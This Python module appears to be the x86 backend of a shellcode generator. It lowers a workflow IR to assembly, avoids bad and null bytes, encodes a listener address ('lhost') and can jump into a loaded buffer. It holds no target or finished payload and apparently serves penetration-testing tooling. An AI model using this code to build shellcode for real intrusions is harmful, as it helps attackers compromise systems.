"""x86 backend: lower validated Workflow IR to assembly text.

Generates the payload section of the assembly output.  Framework stubs,
module loading, API resolution, string construction, and structure
zeroing are handled by the existing build pipeline; this backend emits
only the executable operations (CallAPI, WriteStructField, Compare,
Jump, Terminate).

All stack references go through StackLayout.slot().ebp_ref so the
existing allocation system owns physical offsets.
"""
from __future__ import annotations

import socket
import struct

from ..api_database import STRUCT_DATABASE
from ..build_common import elide_fallthrough_jumps
from ..encode import (
    encode_byte,
    encode_dword,
    safe_add_imm,
    safe_call_mem,
    safe_dword_store,
    safe_lea,
    safe_mem_load,
    safe_mem_store,
    safe_word_store,
)
from ..stack_alloc import StackLayout
from .catalog import get_abi
from .ir import (
    AddressOf,
    AllocateLocal,
    AllocateStruct,
    Block,
    CallAPI,
    CallBuffer,
    Compare,
    ConstructString,
    DefineConstant,
    Immediate,
    Input,
    Jump,
    NameRef,
    Operation,
    StoreLocal,
    SuccessPredicate,
    Terminate,
    TerminateStyle,
    ValueRef,
    Workflow,
    WriteStructField,
    ZeroStruct,
)

_WORD_REG = {
    "eax": "ax", "ebx": "bx", "ecx": "cx", "edx": "dx",
    "esi": "si", "edi": "di", "ebp": "bp", "esp": "sp",
}


def _word_reg(reg: str) -> str:
    """Return the 16-bit sub-register for a 32-bit register name.

    Word-sized struct fields are stored with a `mov word ptr [...], ax`,
    so the 32-bit value register must be narrowed to its 16-bit form.
    """
    return _WORD_REG.get(reg, reg)


def lower_workflow(
    workflow: Workflow,
    layout: StackLayout,
    badchars: set[int],
    config: object | None = None,
) -> str:
    """Lower a validated Workflow IR to x86 assembly text.

    Returns the payload section only.  The caller (WorkflowTemplate.emit
    or compose_asm) is responsible for framework stubs, API resolution,
    string construction, and structure initialization.
    """
    ctx = _LoweringContext(layout, badchars, config)
    lines: list[str] = []

    lines.append(f"; -- Workflow: {workflow.name} --")
    lines.append("")

    compact = getattr(config, "compact", False)

    # Lower each block in original order so that DefineConstant and
    # AllocateStruct ops (declared in the entry block) are recorded before
    # later blocks reference them.
    lowered = {block.name: ctx.lower_block(block) for block in workflow.blocks}

    # Emit terminal blocks (those ending in Terminate, e.g. success/fail)
    # first, behind a short trampoline to the entry block.  This makes every
    # jump to a terminal block run backwards, so its relative displacement has
    # high bytes 0xFF rather than 0x00 and stays clear of a null badchar.  A
    # far forward jump to a trailing fail block would otherwise encode as
    # `e9 xx 00 00 00`, injecting null bytes into the shellcode.
    terminal = [b.name for b in workflow.blocks if _is_terminal(b)]
    normal = [b.name for b in workflow.blocks if not _is_terminal(b)]

    if compact:
        # Compact: Compare ops are elided so execution falls through
        # block-to-block. Keep terminal blocks that are on the success
        # path (true_block targets of any Compare). Drop error-only
        # terminal blocks (those only reachable as false_block targets).
        success_targets: set[str] = set()
        for block in workflow.blocks:
            for op in block.operations:
                if isinstance(op, Compare):
                    success_targets.add(op.true_block)
        keep_terminal = [n for n in terminal if n in success_targets]
        for name in normal:
            lines.extend(lowered[name])
        for name in keep_terminal:
            lines.extend(lowered[name])
    elif terminal and workflow.entry in normal:
        lines.append(f"    jmp  wf_{workflow.entry}")
        lines.append("")
        for name in terminal:
            lines.extend(lowered[name])
        for name in normal:
            lines.extend(lowered[name])
    else:
        for block in workflow.blocks:
            lines.extend(lowered[block.name])

    lines = elide_fallthrough_jumps(lines)
    return "\n".join(lines)


def _is_terminal(block: Block) -> bool:
    """True if the block ends control flow with a Terminate or CallBuffer op."""
    return any(isinstance(op, (Terminate, CallBuffer)) for op in block.operations)


class _LoweringContext:
    """Stateful lowering context for a single workflow."""

    def __init__(
        self,
        layout: StackLayout,
        badchars: set[int],
        config: object | None,
    ) -> None:
        self.layout = layout
        self.bc = badchars
        self.config = config
        self.constants: dict[str, int] = {}
        self.struct_types: dict[str, str] = {}
        self.string_values: dict[str, str] = {}
        self._hang_counter = 0

    def lower_block(self, block: Block) -> list[str]:
        lines: list[str] = []
        lines.append(f"wf_{block.name}:")

        for op in block.operations:
            lines.extend(self._lower_op(op))

        lines.append("")
        return lines

    def _lower_op(self, op: Operation) -> list[str]:
        if isinstance(op, DefineConstant):
            self.constants[op.name] = op.value
            return [f"    ; const {op.name} = 0x{op.value:x}"]

        if isinstance(op, AllocateStruct):
            self.struct_types[op.name] = op.struct_type
            return []

        if isinstance(op, ConstructString):
            self.string_values[op.name] = op.value
            return []

        if isinstance(op, AllocateLocal):
            return []

        if isinstance(op, ZeroStruct):
            return self._lower_zero_struct(op)

        if isinstance(op, StoreLocal):
            return self._lower_store_local(op)

        if isinstance(op, WriteStructField):
            return self._lower_write_struct_field(op)

        if isinstance(op, CallAPI):
            return self._lower_call(op)

        if isinstance(op, Compare):
            return self._lower_compare(op)

        if isinstance(op, Jump):
            return [f"    jmp  wf_{op.target}"]

        if isinstance(op, Terminate):
            return self._lower_terminate(op)

        if isinstance(op, CallBuffer):
            return self._lower_call_buffer(op)

        return [f"    ; unhandled: {type(op).__name__}"]

    def _resolve_value(self, ref: ValueRef) -> tuple[list[str], str]:
        """Resolve a value ref to (setup_lines, register_or_immediate).

        Returns assembly lines that place the value into eax, and "eax"
        as the resolved operand.  For Immediate(0), returns xor eax,eax.
        """
        if isinstance(ref, Immediate):
            if ref.value == 0:
                return (["    xor  eax, eax"], "eax")
            lines = list(encode_dword(ref.value, self.bc, "eax"))
            return (lines, "eax")

        if isinstance(ref, NameRef):
            name = ref.name
            if name in self.constants:
                val = self.constants[name]
                if val == 0:
                    return (["    xor  eax, eax"], "eax")
                lines = list(encode_dword(val, self.bc, "eax"))
                return (lines, "eax")
            offset = -self.layout.slot(name).offset
            lines = list(safe_mem_load("eax", "ebp", offset, self.bc))
            return (lines, "eax")

        if isinstance(ref, AddressOf):
            name = ref.name
            stype = self.struct_types.get(name)
            if stype is not None:
                offset = -self.layout.slot(stype).offset
            else:
                offset = -self.layout.slot(name).offset
            lines = list(safe_lea("eax", "ebp", offset, self.bc))
            return (lines, "eax")

        if isinstance(ref, Input):
            return self._resolve_input(ref)

        return ([], "eax")

    def _resolve_input(self, ref: Input) -> tuple[list[str], str]:
        """Resolve a config-derived input to a value in eax."""
        if self.config is None:
            return ([f"    ; WARNING: no config for Input('{ref.name}')"], "eax")

        name = ref.name
        val = getattr(self.config, name, None)
        if val is None:
            return ([f"    ; WARNING: config has no '{name}'"], "eax")

        if isinstance(val, int):
            if val == 0:
                return (["    xor  eax, eax"], "eax")
            lines = list(encode_dword(val, self.bc, "eax"))
            return (lines, "eax")

        if isinstance(val, str):
            if name == "lhost":
                ip_le = struct.unpack("<I", socket.inet_aton(val))[0]
                lines = list(encode_dword(ip_le, self.bc, "eax"))
                return (lines, "eax")
            offset = -self.layout.slot(name).offset
            lines = list(safe_lea("eax", "ebp", offset, self.bc))
            return (lines, "eax")

        return ([f"    ; WARNING: cannot resolve Input('{name}')"], "eax")

    def _lower_call(self, op: CallAPI) -> list[str]:
        """Lower a CallAPI to stdcall push sequence + call.

        LoadLibraryA calls whose target DLL already has a module-base slot
        in the layout are elided: the build pipeline loaded them, so we
        just read the stored base instead of incrementing the ref-count.
        """
        elided = self._try_elide_loadlib(op)
        if elided is not None:
            return elided

        lines: list[str] = []
        api_off = -self.layout.slot(op.api_name).offset

        abi = get_abi(op.api_name)
        arg_names = []
        if abi:
            arg_names = [a.name for a in abi.arguments]

        lines.append("")
        proto = f"{op.api_name}({', '.join(arg_names)})" if arg_names else op.api_name
        lines.append(f"    ; {proto}")

        reversed_args = list(reversed(op.arguments))
        reversed_names = list(reversed(arg_names)) if arg_names else [
            f"arg{i}" for i in range(len(reversed_args) - 1, -1, -1)
        ]

        for arg, name in zip(reversed_args, reversed_names):
            setup, reg = self._resolve_value(arg)
            lines.extend(setup)
            lines.append(f"    push {reg:24s} ; {name}")

        lines.extend(safe_call_mem("ebp", api_off, self.bc))

        if op.result is not None:
            result_off = -self.layout.slot(op.result).offset
            lines.extend(safe_mem_store("ebp", result_off, "eax", self.bc))
            lines.append(f"    ; -> {op.result}")

        return lines

    def _try_elide_loadlib(self, op: CallAPI) -> list[str] | None:
        """If this is a LoadLibraryA call for a DLL already loaded by the
        build pipeline (i.e. it has a module-base slot in the layout),
        return a load-from-slot sequence instead of a call."""
        if op.api_name != "LoadLibraryA" or len(op.arguments) != 1:
            return None
        arg = op.arguments[0]
        if not isinstance(arg, AddressOf):
            return None
        dll_name = self.string_values.get(arg.name)
        if dll_name is None:
            return None
        try:
            mod_slot = self.layout.slot(dll_name)
        except KeyError:
            return None
        if mod_slot.category != "module_base":
            return None
        lines: list[str] = []
        lines.append("")
        lines.append(f"    ; LoadLibraryA({dll_name}) elided: already loaded by pipeline")
        if op.result is not None:
            mod_off = -mod_slot.offset
            result_off = -self.layout.slot(op.result).offset
            lines.extend(safe_mem_load("eax", "ebp", mod_off, self.bc))
            lines.extend(safe_mem_store("ebp", result_off, "eax", self.bc))
            lines.append(f"    ; -> {op.result}")
        return lines

    def _lower_store_local(self, op: StoreLocal) -> list[str]:
        """Lower a StoreLocal to a mov into the local's stack slot."""
        setup, reg = self._resolve_value(op.value)
        offset = -self.layout.slot(op.name).offset
        lines = list(setup)
        lines.extend(safe_mem_store("ebp", offset, reg, self.bc))
        lines.append(f"    ; -> {op.name}")
        return lines

    def _lower_write_struct_field(self, op: WriteStructField) -> list[str]:
        """Lower a WriteStructField to a mov into the struct's field offset."""
        stype = self.struct_types.get(op.struct_name)
        if stype is None:
            return [f"    ; ERROR: WriteStructField '{op.struct_name}' has no known type"]

        st_rec = STRUCT_DATABASE.get(stype)
        if st_rec is None:
            return [f"    ; ERROR: struct type '{stype}' not in database"]

        field_info = None
        for f in st_rec.fields:
            if f.name == op.field_name:
                field_info = f
                break

        if field_info is None:
            return [f"    ; ERROR: field '{op.field_name}' not in '{stype}'"]

        lines: list[str] = []
        lines.append(f"    ; {op.struct_name}.{op.field_name}")

        setup, reg = self._resolve_value(op.value)
        lines.extend(setup)

        slot_obj = self.layout.slot(stype)
        struct_base_offset = -slot_obj.offset
        field_abs = struct_base_offset + field_info.offset

        if field_info.size <= 2:
            lines.extend(safe_word_store("ebp", field_abs, _word_reg(reg), self.bc))
        else:
            lines.extend(safe_dword_store("ebp", field_abs, reg, self.bc))

        return lines

    def _lower_zero_struct(self, op: ZeroStruct) -> list[str]:
        """Zero-initialize a struct on the stack via dword loop or rep stosd."""
        stype = self.struct_types.get(op.name)
        if stype is None:
            return [f"    ; ERROR: ZeroStruct '{op.name}' has no known type"]

        st_rec = STRUCT_DATABASE.get(stype)
        if st_rec is None:
            return [f"    ; ERROR: struct type '{stype}' not in database"]

        size = st_rec.size
        slot = self.layout.slot(stype)
        offset = -slot.offset

        dwords = size // 4
        compact = getattr(self.config, "compact", False)
        lines: list[str] = []
        lines.append(f"    ; zero {op.name} ({stype}, 0x{size:x} bytes)")
        lines.append("    xor  eax, eax")
        lines.extend(safe_lea("edi", "ebp", offset, self.bc))

        if compact or dwords > 4:
            lines.append("    xor  ecx, ecx")
            lines.extend(encode_byte(dwords, self.bc, "cl"))
            if compact:
                lines.append("    cld")
                lines.append("    rep stosd")
            else:
                loop_label = f"wf_zero_{op.name}"
                lines.append(f"{loop_label}:")
                lines.append("    mov  [edi], eax")
                # EAX (zero), ECX (loop counter) and EDI (write ptr) are all
                # live; LOOP consumes no arithmetic flags. lea needs no scratch.
                lines.extend(safe_add_imm(
                    "edi", 4, self.bc,
                    live=frozenset({"eax", "ecx", "edi"}), flags_needed=frozenset(),
                ))
                lines.append(f"    loop {loop_label}")
        else:
            for i in range(dwords):
                lines.extend(safe_dword_store("edi", i * 4, "eax", self.bc, tmp="ecx"))

        return lines

    def _lower_compare(self, op: Compare) -> list[str]:
        """Lower a Compare to test/cmp + conditional jump.

        In compact mode, skip the check entirely: execution falls through
        to the true_block (success path) unconditionally. On API failure
        the shellcode will crash, which is acceptable for size-optimized
        payloads.
        """
        compact = getattr(self.config, "compact", False)
        if compact:
            return [f"    ; (compact: skip {op.value} check)"]

        lines: list[str] = []
        offset = -self.layout.slot(op.value).offset

        lines.extend(safe_mem_load("eax", "ebp", offset, self.bc))

        if op.predicate == SuccessPredicate.NONZERO:
            lines.append("    test eax, eax")
            lines.append(f"    jnz  wf_{op.true_block}")
            lines.append(f"    jmp  wf_{op.false_block}")
        elif op.predicate == SuccessPredicate.ZERO:
            lines.append("    test eax, eax")
            lines.append(f"    jz   wf_{op.true_block}")
            lines.append(f"    jmp  wf_{op.false_block}")
        elif op.predicate == SuccessPredicate.NULL:
            lines.append("    test eax, eax")
            lines.append(f"    jz   wf_{op.true_block}")
            lines.append(f"    jmp  wf_{op.false_block}")
        elif op.predicate == SuccessPredicate.INVALID_HANDLE:
            lines.extend(encode_dword(0xFFFFFFFF, self.bc, "ecx"))
            if 0x3b in self.bc:
                lines.append("    sub  eax, ecx")
            else:
                lines.append("    cmp  eax, ecx")
            lines.append(f"    jne  wf_{op.true_block}")
            lines.append(f"    jmp  wf_{op.false_block}")
        elif op.predicate == SuccessPredicate.SIGNED_NEGATIVE:
            lines.append("    test eax, eax")
            lines.append(f"    jns  wf_{op.true_block}")
            lines.append(f"    jmp  wf_{op.false_block}")

        return lines

    def _lower_call_buffer(self, op: CallBuffer) -> list[str]:
        """Lower a CallBuffer to load the buffer address and jump to it."""
        lines: list[str] = []
        offset = -self.layout.slot(op.name).offset
        lines.append(f"    ; jump to buffer '{op.name}'")
        lines.extend(safe_mem_load("eax", "ebp", offset, self.bc))
        lines.append("    jmp  eax")
        return lines

    def _lower_terminate(self, op: Terminate) -> list[str]:
        if op.style == TerminateStyle.HANG:
            label = f"wf_hang_{self._hang_counter}"
            self._hang_counter += 1
            return [
                f"{label}:",
                f"    jmp  {label}",
            ]
        return ["    ; unknown terminate style"]
